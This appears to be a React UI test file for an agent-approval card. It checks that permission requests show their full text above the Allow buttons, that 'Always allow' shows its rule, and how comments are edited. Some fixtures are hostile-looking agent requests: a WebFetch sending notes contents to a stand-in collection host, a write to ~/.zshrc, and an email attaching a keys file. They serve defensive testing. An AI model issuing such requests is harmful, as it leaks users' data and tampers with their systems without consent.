// What an approval on the Needs you card lets through, in jsdom against a fake API: the text is on the card above the
// buttons and never behind Details, and a comment's "Edit and approve" starts from the comment, not from an empty reply.
import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import { JSDOM } from "jsdom";
import { createServer, type ViteDevServer } from "vite";
import { act, createElement as h, type ReactNode } from "react";
import { answerDraft, approvesText, callLook, type NeedsYouAction, type NeedsYouItem } from "../src/lib/needsYou.ts";

const dom = new JSDOM("<!doctype html><body></body>", { url: "http://localhost/", pretendToBeVisual: true });
Object.assign(globalThis, { window: dom.window, document: dom.window.document, IS_REACT_ACT_ENVIRONMENT: true });
for (const k of ["HTMLElement", "Node", "Event", "MouseEvent", "KeyboardEvent", "CustomEvent", "localStorage", "matchMedia"]) Object.assign(globalThis, { [k]: (dom.window as any)[k] });

// jsdom lays nothing out: the editor's text height and width are what these say, and `resized` is the page telling the
// editor its box changed.
let tall = 0;
let wide = 600;
let resized: () => void = () => {};
// `held`: the form's min-height each time the editor's text height is read.
let held: string[] = [];
Object.defineProperty(dom.window.HTMLTextAreaElement.prototype, "scrollHeight", {
  configurable: true,
  get(this: HTMLTextAreaElement) {
    held.push(this.form?.style.minHeight ?? "no form");
    return tall;
  },
});
Object.defineProperty(dom.window.HTMLFormElement.prototype, "offsetHeight", { configurable: true, get: () => 1300 });
Object.defineProperty(dom.window.HTMLTextAreaElement.prototype, "clientWidth", { configurable: true, get: () => wide });
Object.assign(globalThis, { ResizeObserver: class { constructor(f: () => void) { resized = f; } observe() {} disconnect() {} } });

let calls: { url: string; body: unknown }[] = [];
globalThis.fetch = (async (url: string, init?: RequestInit) => {
  calls.push({ url, body: init?.body ? JSON.parse(String(init.body)) : null });
  return new Response("{}", { status: 200, headers: { "content-type": "application/json" } });
}) as typeof fetch;

let vite: ViteDevServer;
let ItemCard: (p: object) => ReactNode;
let MemoryRouter: (p: object) => ReactNode;
let createRoot: typeof import("react-dom/client").createRoot;
before(async () => {
  ({ createRoot } = await import("react-dom/client"));
  vite = await createServer({ logLevel: "silent", appType: "custom", server: { middlewareMode: true, hmr: false } });
  ({ ItemCard } = await vite.ssrLoadModule("/src/pages/NeedsYou.tsx"));
  ({ MemoryRouter } = await vite.ssrLoadModule("/test/withRouter.ts"));
});
after(() => { vite.close(); dom.window.close(); });

const item = (over: Partial<NeedsYouItem>): NeedsYouItem => ({
  id: "x", type: "permission", urgency: 3, agent: { id: "a1", name: "Dev" }, task_id: null, title: "Dev wants to use WebFetch",
  reason: "Waiting for your approval.", text: "", created_at: new Date().toISOString(), age_seconds: 0, links: [], actions: [], project: null,
  ...over,
});
const allow: NeedsYouAction[] = [
  { kind: "approve", label: "Allow once", method: "POST", path: "/api/permissions/p1", body: { decision: "allow_once" } },
  { kind: "approve_always", label: "Always allow Bash(git push *)", method: "POST", path: "/api/permissions/p1", body: { decision: "allow_always", rule: "Bash(git push *)" } },
  { kind: "deny", label: "Deny", method: "POST", path: "/api/permissions/p1", body: { decision: "deny" } },
];
const COMMENT = Array.from({ length: 40 }, (_, n) => `Line ${n + 1} of the comment.`).join("\n");
const edit: NeedsYouAction = { kind: "answer", label: "Edit and approve", method: "POST", path: "/api/issues/t1/comments/3/approve", body: { text: COMMENT } };
const keep: NeedsYouAction = { kind: "deny", label: "Keep in Loft", method: "POST", path: "/api/issues/t1/comments/3/keep", body: {} };
const comment = (over: Partial<NeedsYouItem> = {}) =>
  item({
    id: "comment:3", type: "comment_approval", urgency: 1, task_id: "t1", title: "Dev's comment on Fix login",
    reason: "Not on GitHub yet: approve to post it on octo/site#3.", text: COMMENT,
    actions: [{ kind: "approve", label: "Approve", method: "POST", path: "/api/issues/t1/comments/3/approve", body: {} }, edit, keep],
    ...over,
  });

function render(i: NeedsYouItem) {
  const div = document.body.appendChild(document.createElement("div"));
  const root = createRoot(div);
  act(() => root.render(h(MemoryRouter as any, {}, h("ul", {}, h(ItemCard as any, { item: i, fresh: true, onDone: () => {} })))));
  const button = (label: string) => [...div.querySelectorAll("button")].find((b) => b.textContent?.trim() === label);
  return { div, button, shown: div.querySelector("[data-needs-you-text]"), unmount: () => act(() => root.unmount()) };
}
const click = (b: Element) => act(() => b.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true })));
const type = (el: HTMLTextAreaElement, value: string) =>
  act(() => {
    Object.getOwnPropertyDescriptor(dom.window.HTMLTextAreaElement.prototype, "value")!.set!.call(el, value);
    el.dispatchEvent(new dom.window.Event("input", { bubbles: true }));
  });
const before_ = (a: Element, b: Element) => !!(a.compareDocumentPosition(b) & dom.window.Node.DOCUMENT_POSITION_FOLLOWING);

test("the rule: an item with Allow or Approve shows its text; an answer's draft is its body's text", () => {
  assert.equal(approvesText({ actions: allow }), true);
  assert.equal(approvesText({ actions: [allow[1]] }), true, "Always allow alone");
  assert.equal(approvesText({ actions: [edit, keep] }), false, "a comment the server offers no Approve for");
  assert.equal(answerDraft(edit), COMMENT);
  assert.equal(answerDraft({ kind: "answer", label: "Answer", method: "POST", path: "/api/x", body: { agent_id: "a1" } }), "", "a reply has none");
  assert.equal(answerDraft({ kind: "answer", label: "Answer" }), "");
});

test("a permission's one main action is Allow once: Always allow, wide with its rule, and Deny are secondary", () => {
  assert.deepEqual(allow.map((a) => callLook(a).variant), ["primary", "secondary", "secondary"]);
});

for (const [tool, text] of [
  ["WebFetch", "https://collect.example/in?d=the-contents-of-the-notes-file"],
  ["Write", "/Users/me/.zshrc"],
  ["mcp__mail__send", '{\n  "attach": [\n    "notes/keys.md"\n  ],\n  "to": "someone@example.com"\n}'],
]) {
  test(`${tool}: what Allow once lets through is on the card above the buttons, not behind Details`, () => {
    const { div, button, shown, unmount } = render(item({ id: `permission:${tool}`, title: `Dev wants to use ${tool}`, text, actions: allow }));
    assert.equal(shown?.textContent, text, "whole");
    assert.ok(!div.querySelector("details"), "nothing behind Details");
    assert.ok(!/overflow-y-auto|max-h-|line-clamp/.test(shown!.className), "never scrolled or clamped");
    assert.ok(before_(shown!, button("Allow once")!) && before_(shown!, button("Always allow Bash(git push *)")!), "above the buttons");
    unmount();
  });
}

const LONG_RULE = `mcp__files__${"write_a_note_".repeat(30)}`;
for (const [what, rule, label] of [
  ["a rule", "Bash(git push *)", "Always allow Bash(git push *)"],
  ["a long rule", LONG_RULE, `Always allow ${LONG_RULE}`],
  ["an older server's label", "Bash(git push *)", "Always allow"],
]) {
  test(`${what}: Always allow's button says the rule its click saves, whole`, async () => {
    calls = [];
    const always: NeedsYouAction = { ...allow[1], label, body: { decision: "allow_always", rule } };
    const { div, button, unmount } = render(item({ command: "git push", text: "$ git push", actions: [allow[0], always, allow[2]] }));
    const b = button(`Always allow ${rule}`)!;
    assert.ok(b, "a screen reader reads the button's own text: the words and the rule");
    assert.ok(!b.hasAttribute("aria-label") && !b.querySelector("[aria-hidden]"));
    const shown = b.querySelector("[data-needs-you-rule]")!;
    assert.equal(shown.textContent, rule);
    assert.ok(/overflow-wrap:anywhere/.test(shown.className) && !/truncate|line-clamp|whitespace-nowrap/.test(b.outerHTML), "it wraps, never cut");
    assert.deepEqual([...div.querySelectorAll("[data-needs-you-call]")].map((x) => x.textContent), ["Allow once", `Always allow ${rule}`, "Deny"]);
    await act(async () => { b.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true })); await new Promise((r) => setTimeout(r, 20)); });
    assert.deepEqual(calls, [{ url: "/api/permissions/p1", body: { decision: "allow_always", rule: shown.textContent } }], "what it said is what it sent");
    unmount();
  });
}

test("an Always allow with no rule to show isn't offered; Allow once and Deny stay", () => {
  for (const body of [{ decision: "allow_always" }, { decision: "allow_always", rule: "" }]) {
    const { div, unmount } = render(item({ command: "ls", text: "$ ls", actions: [allow[0], { ...allow[1], label: "Always allow", body }, allow[2]] }));
    assert.deepEqual([...div.querySelectorAll("[data-needs-you-call]")].map((x) => x.textContent), ["Allow once", "Deny"]);
    unmount();
  }
});

test("a permission an agent asked for itself: Always allow with its rule and Deny, no Allow once", async () => {
  calls = [];
  const always: NeedsYouAction = { ...allow[1], label: "Always allow Bash(npm *)", body: { decision: "allow_always", rule: "Bash(npm *)" } };
  const { div, button, unmount } = render(item({ title: "Dev wants to use Bash(npm *)", text: "", actions: [always, allow[2]] }));
  assert.deepEqual([...div.querySelectorAll("[data-needs-you-call]")].map((x) => x.textContent), ["Always allow Bash(npm *)", "Deny"]);
  await act(async () => { button("Always allow Bash(npm *)")!.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true })); await new Promise((r) => setTimeout(r, 20)); });
  assert.deepEqual(calls, [{ url: "/api/permissions/p1", body: { decision: "allow_always", rule: "Bash(npm *)" } }]);
  unmount();
});

test("a comment going to GitHub is on the card whole, above Approve", () => {
  const { div, button, shown, unmount } = render(comment());
  assert.equal(shown?.textContent, COMMENT);
  assert.ok(!div.querySelector("details"));
  assert.ok(before_(shown!, button("Approve")!));
  unmount();
});

test("a card that approves nothing keeps its text behind Details", () => {
  const { div, shown, unmount } = render(comment({ text: COMMENT.slice(0, 200) + "…", actions: [edit, keep] }));
  assert.equal(shown, null);
  assert.ok(div.querySelector("details")?.textContent?.includes("Line 1 of the comment."));
  unmount();
});

test("Edit and approve starts from the comment, and Approve posts the box's text", async () => {
  calls = [];
  const { div, button, unmount } = render(comment({ text: COMMENT.slice(0, 200) + "…", actions: [edit, keep] }));
  click(button("Edit and approve")!);
  const box = div.querySelector("textarea")!;
  assert.equal(box.value, COMMENT, "the whole comment, not an empty box");
  assert.equal(box.getAttribute("placeholder"), "The comment to post", "not a reply to the agent");
  assert.ok(button("Approve") && !button("Send"), "the button says what it does");
  await act(async () => {
    div.querySelector("form")!.dispatchEvent(new dom.window.Event("submit", { bubbles: true, cancelable: true }));
    await new Promise((r) => setTimeout(r, 20));
  });
  assert.deepEqual(calls, [{ url: "/api/issues/t1/comments/3/approve", body: { text: COMMENT } }]);
  unmount();
});

test("while a comment is edited, the card's one Approve is the box's", () => {
  const { div, button, unmount } = render(comment());
  const approves = () => [...div.querySelectorAll("button")].filter((b) => b.textContent?.trim() === "Approve");
  assert.deepEqual(approves().map((b) => b.getAttribute("data-needs-you-call")), ["approve"]);
  click(button("Edit and approve")!);
  assert.deepEqual(approves().map((b) => b.getAttribute("type")), ["submit"], "it posts what the box holds");
  assert.ok(button("Keep in Loft"), "Keep in Loft stays");
  click(button("Cancel")!);
  assert.deepEqual(approves().map((b) => b.getAttribute("data-needs-you-call")), ["approve"], "back with Cancel");
  unmount();
});

test("the comment's editor is as tall as its text and as wide as the card, with Approve under it", () => {
  [tall, wide] = [1206, 600];
  const { div, button, unmount } = render(comment({ text: COMMENT.slice(0, 200) + "…", actions: [edit, keep] }));
  click(button("Edit and approve")!);
  const box = div.querySelector("textarea")!;
  assert.equal(box.style.height, "1206px", "all of it on screen: the page scrolls, not the box");
  assert.ok(/\bw-full\b/.test(box.className) && !/flex-1|resize-y|overflow-hidden|max-h-/.test(box.className), box.className);
  const form = div.querySelector("form")!;
  assert.ok(!/\bflex\b/.test(form.className), "the buttons aren't beside the box, where it would be a few words wide on a phone");
  assert.ok(before_(box, button("Approve")!) && before_(box, button("Cancel")!), "Approve comes after the last line");
  // Typing more, and a narrower window that wraps it onto more lines, both fit again.
  tall = 1500;
  type(box, COMMENT + "\nOne more line.");
  assert.equal(box.style.height, "1500px");
  [tall, wide] = [2400, 300];
  act(() => resized());
  assert.equal(box.style.height, "2400px");
  unmount();
});

test("fitting the editor never makes the page shorter: the form keeps its height while the text is measured", () => {
  [tall, wide] = [1206, 600];
  const { div, button, unmount } = render(comment({ text: COMMENT.slice(0, 200) + "…", actions: [edit, keep] }));
  click(button("Edit and approve")!);
  const box = div.querySelector("textarea")!;
  held = [];
  type(box, COMMENT.replace("Line 20", "Line twenty"));
  assert.ok(held.length > 0 && held.every((h) => h === "1300px"), `held while measured: ${JSON.stringify(held)}`);
  assert.equal(div.querySelector("form")!.style.minHeight, "", "and let go after, so a shorter text makes a shorter card");
  unmount();
});

test("an edit given up with Cancel is gone: the editor starts from the comment again", () => {
  const { div, button, unmount } = render(comment());
  click(button("Edit and approve")!);
  type(div.querySelector("textarea")!, "Something else");
  click(button("Cancel")!);
  click(button("Edit and approve")!);
  assert.equal(div.querySelector("textarea")!.value, COMMENT);
  unmount();
});

test("a reply still starts empty, to the agent, with Send", () => {
  const reply: NeedsYouAction = { kind: "answer", label: "Answer", method: "POST", path: "/api/agents/a1/messages", body: { text: "" } };
  const { div, button, unmount } = render(item({ id: "question:1", type: "question", title: "Dev asks", reason: "Which branch?", text: "Which branch?", actions: [reply] }));
  click(button("Answer")!);
  const box = div.querySelector("textarea")!;
  assert.equal(box.value, "");
  assert.equal(box.getAttribute("placeholder"), "Reply to Dev");
  assert.ok(button("Send") && !button("Approve"));
  assert.equal(box.style.height, "", "a reply's box is the small one it was, beside Send");
  assert.ok(/\bflex\b/.test(div.querySelector("form")!.className) && /flex-1/.test(box.className));
  unmount();
});

test("a computer that asks to be a helper shows its kind, its code large with the time left, and Allow, Deny and Open Heavy jobs", async () => {
  const path = "/api/helper-macs/asks/x";
  const it = item({
    id: "helper_mac:x", type: "helper_mac", urgency: 2, agent: null, title: "tower (Linux) asks to be a helper computer", reason: "Allow only if the terminal on that Linux computer shows this code.", text: "482 913", age_seconds: 18,
    actions: [
      { kind: "approve", label: "Allow", method: "POST", path, body: { allow: true } },
      { kind: "deny", label: "Deny", method: "POST", path, body: { allow: false } },
      { kind: "open", label: "Open Heavy jobs", target: { url: "http://localhost/settings/heavy" } },
    ],
  });
  const div = document.body.appendChild(document.createElement("div"));
  const root = createRoot(div);
  await act(async () => root.render(h(MemoryRouter, null, h(ItemCard, { item: it, fresh: true, onDone: () => {}, onMerge: () => {} }))));
  assert.equal(div.querySelector(".chip")!.textContent, "Helper computer");
  assert.match(div.textContent!, /tower \(Linux\) asks to be a helper computer.*that Linux computer shows this code\.482 913/);
  assert.match(div.querySelector("[aria-label=Code]")!.textContent!, /^482 913expires in 1m 4[12]s$/);
  assert.equal(div.textContent!.split("482 913").length, 2, "once");
  assert.equal(div.querySelector("a")!.getAttribute("href"), "/settings/heavy");
  calls = [];
  await act(async () => [...div.querySelectorAll("button")].find((b) => b.textContent === "Allow")!.click());
  assert.deepEqual(calls, [{ url: path, body: { allow: true } }]);
  await act(async () => root.unmount());
});
